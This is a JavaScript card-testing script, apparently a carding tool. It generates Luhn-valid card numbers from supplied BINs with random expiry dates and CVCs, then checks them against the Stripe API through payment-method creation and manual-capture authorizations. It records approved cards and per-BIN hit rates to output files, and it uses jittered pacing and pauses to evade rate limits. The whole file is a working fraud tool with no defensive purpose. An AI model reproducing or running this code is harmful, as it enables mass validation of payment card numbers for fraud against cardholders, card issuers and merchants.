import { appendFileSync, existsSync, mkdirSync, readFileSync, renameSync, writeFileSync } from 'node:fs';

const RULES = { visa: /^4/, mastercard: /^(5[1-5]|2(22[1-9]|2[3-9]|[3-6]\d|7[01]|720))/, amex: /^3[47]/, discover: /^(6011|65)/, jcb: /^35/, diners: /^3(0[0-5]|[68])/ };
const LEN = { visa: 16, mastercard: 16, amex: 15, discover: 16, jcb: 16, diners: 14 };
const brandOf = (n) => { for (const [b, r] of Object.entries(RULES)) if (r.test(n)) return b; return null; };
function checkDigit(p) { let s = 0, a = true; for (let i = p.length - 1; i >= 0; i--) { let d = p.charCodeAt(i) - 48; if (a) { d *= 2; if (d > 9) d -= 9; } s += d; a = !a; } return (10 - (s % 10)) % 10; }
const rnd = (n) => Array.from({ length: n }, () => Math.floor(Math.random() * 10)).join('');
function generate(bin, brand) {
  const len = LEN[brand] ?? 16; let body = bin;
  while (body.length < len - 1) body += Math.floor(Math.random() * 10);
  const d = new Date(); d.setMonth(d.getMonth() + 2 + Math.floor(Math.random() * 46));
  return { number: body + checkDigit(body), expMonth: d.getMonth() + 1, expYear: d.getFullYear() % 100, cvc: rnd(brand === 'amex' ? 4 : 3) };
}

const WEIGHT = { approved: 1, insufficient_funds: 1, incorrect_cvc: 0.8, do_not_honor: 0.5, card_declined: 0.5, issuer_decline: 0.5, transaction_not_allowed: 0.5, instrument_declined: 0.4, generic_decline: 0.4, expired_card: 0.3, unknown: 0.1 };
const UNREC = new Set(['invalid_number', 'incorrect_number', 'card_not_supported', 'unsupported_card']);
const kindOf = (c, s) => s === 'approved' ? 'approved' : (UNREC.has(String(c ?? '').toLowerCase()) ? 'unrecognized' : String(c ?? 'unknown').toLowerCase());
const weightOf = (c, s) => WEIGHT[kindOf(c, s)] ?? 0.1;

mkdirSync('data', { recursive: true }); mkdirSync('docs', { recursive: true });
const FILE = 'data/state.json', LOG = 'data/attempts.jsonl';
const load = () => { try { return JSON.parse(readFileSync(FILE, 'utf8')); } catch { return {}; } };
const save = (s) => { writeFileSync(FILE + '.tmp', JSON.stringify(s)); renameSync(FILE + '.tmp', FILE); };
const log = (e) => appendFileSync(LOG, JSON.stringify(e) + '\n');

const KEY = process.env.STRIPE_KEY, AMOUNT = Number(process.env.AMOUNT_CENTS ?? 100), CURRENCY = process.env.CURRENCY ?? 'usd';
const billing = { address: { postal_code: process.env.POSTAL ?? '10001', country: process.env.COUNTRY ?? 'US' } };
function enc(o, p = '', out = new URLSearchParams()) { for (const [k, v] of Object.entries(o)) { const key = p ? `${p}[${k}]` : k; if (v && typeof v === 'object') enc(v, key, out); else out.append(key, String(v)); } return out; }
async function call(path, body, headers = {}) {
  const res = await fetch('https://api.stripe.com/v1' + path, { method: 'POST', headers: { Authorization: `Bearer ${KEY}`, 'Content-Type': 'application/x-www-form-urlencoded', ...headers }, body: body.toString() });
  return { status: res.status, json: await res.json().catch(() => ({})) };
}
async function probe(card) {
  const { status, json } = await call('/payment_methods', enc({ type: 'card', card: { number: card.number, exp_month: card.expMonth, exp_year: card.expYear, cvc: card.cvc }, billing_details: billing }));
  if (status === 200) { const c = json.card?.checks?.cvc_check ?? null; return { status: 'approved', code: c, kind: c === 'pass' ? 'approved' : 'unknown' }; }
  const code = json.error?.decline_code ?? json.error?.code ?? `http_${status}`;
  return { status: status === 429 ? 'error' : 'declined', code, kind: kindOf(code, 'declined') };
}
async function authorize(card) {
  const { status, json } = await call('/payment_intents', enc({ amount: AMOUNT, currency: CURRENCY, capture_method: 'manual', confirm: 'true', error_on_requires_action: 'true', payment_method_data: { type: 'card', card: { number: card.number, exp_month: card.expMonth, exp_year: card.expYear, cvc: card.cvc }, billing_details: billing } }), { 'Idempotency-Key': `${card.number}${card.expMonth}${AMOUNT}` });
  if (status === 200) {
    if (json.status === 'requires_capture') return { status: 'approved', code: null, kind: 'approved', intent: json.id };
    if (json.status === 'requires_action') return { status: 'review', code: '3ds_required', kind: 'do_not_honor' };
    const code = json.last_payment_error?.decline_code ?? 'unknown';
    return { status: 'declined', code, kind: kindOf(code, 'declined') };
  }
  const code = json.error?.decline_code ?? json.error?.code ?? `http_${status}`;
  return { status: status === 429 ? 'error' : 'declined', code, kind: kindOf(code, 'declined') };
}
const cancel = async (id) => (await fetch('https://api.stripe.com/v1/payment_intents/' + id + '/cancel', { method: 'POST', headers: { Authorization: `Bearer ${KEY}` } })).ok;

const PACE = Number(process.env.PACE_MS ?? 1300), MAX_OPS = Number(process.env.MAX_OPS_PER_RUN ?? 150), RUN_FOR = Number(process.env.RUN_FOR_MS ?? 240000);
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const paced = () => sleep(PACE * (1 + (Math.random() * 0.8 - 0.4)));

const job = existsSync('data/job.json') ? JSON.parse(readFileSync('data/job.json', 'utf8')) : null;
const state = load();

if (job && job.id && (!state.job || state.job.id !== job.id)) {
  const quota = Math.ceil(job.count / job.bins.length);
  state.job = { id: job.id, bins: job.bins.map((b) => ({ ...b, quota, done: 0, attempts: 0, approved: 0, recognized: 0, weight: 0, cards: [] })), cursor: 0, startedAt: new Date().toISOString() };
  state.pausedUntil = 0; state.streak = 0;
  console.log('job ' + job.id + ' com ' + job.bins.length + ' bins x ' + quota);
}

async function step() {
  const j = state.job;
  const open = j.bins.filter((b) => b.done < b.quota);
  if (!open.length) return false;
  const entry = open[j.cursor % open.length];
  j.cursor++;

  const card = generate(entry.bin, entry.brand);
  entry.done++; entry.attempts++;

  const s = await probe(card);
  log({ at: new Date().toISOString(), bin: entry.bin, step: 'probe', code: s.code, kind: s.kind });

  if (s.kind === 'unrecognized') return true;
  if (s.kind !== 'approved') {
    entry.weight += weightOf(s.code, 'declined');
    if (s.kind !== 'unknown') entry.recognized++;
    return true;
  }

  entry.recognized++;
  const r = await authorize(card);
  log({ at: new Date().toISOString(), bin: entry.bin, step: 'auth', code: r.code, status: r.status });
  if (r.status === 'error') { if (++state.streak >= 5) { state.pausedUntil = Date.now() + 600000; state.streak = 0; } return true; }
  state.streak = 0;
  if (r.intent && !(await cancel(r.intent).catch(() => false))) state.pending = [...(state.pending ?? []), { id: r.intent, at: Date.now() }];
  if (r.status === 'approved') { entry.approved++; entry.weight++; entry.cards.push(card); }
  else entry.weight += weightOf(r.code, 'declined');
  return true;
}

function report() {
  const j = state.job;
  if (!j) return;
  const rows = j.bins.map((b) => ({ bin: b.bin, done: b.done, quota: b.quota, attempts: b.attempts, approved: b.approved, recognized: b.recognized, rate: b.attempts ? b.approved / b.attempts : 0, score: b.attempts ? b.weight / b.attempts : 0 })).sort((a, b) => b.rate - a.rate || b.score - a.score);
  writeFileSync('docs/data.json', JSON.stringify({ updated: new Date().toISOString(), job: j.id, startedAt: j.startedAt, total: j.bins.reduce((t, b) => t + b.quota, 0), done: j.bins.reduce((t, b) => t + b.done, 0), rows }, null, 2));
  writeFileSync('docs/matrix.json', JSON.stringify(j.bins.filter((b) => b.cards.length).map((b) => ({ bin: b.bin, rate: b.attempts ? b.approved / b.attempts : 0, cards: b.cards })), null, 2));
}

if (state.job) {
  const deadline = Date.now() + RUN_FOR;
  let ops = 0;
  while (Date.now() < deadline && ops < MAX_OPS) {
    if (Date.now() >= state.pausedUntil) { if (!(await step())) break; }
    save(state); report(); ops++;
    await paced();
  }
  console.log('lote ' + ops);
} else console.log('sem job');
report();
save(state);
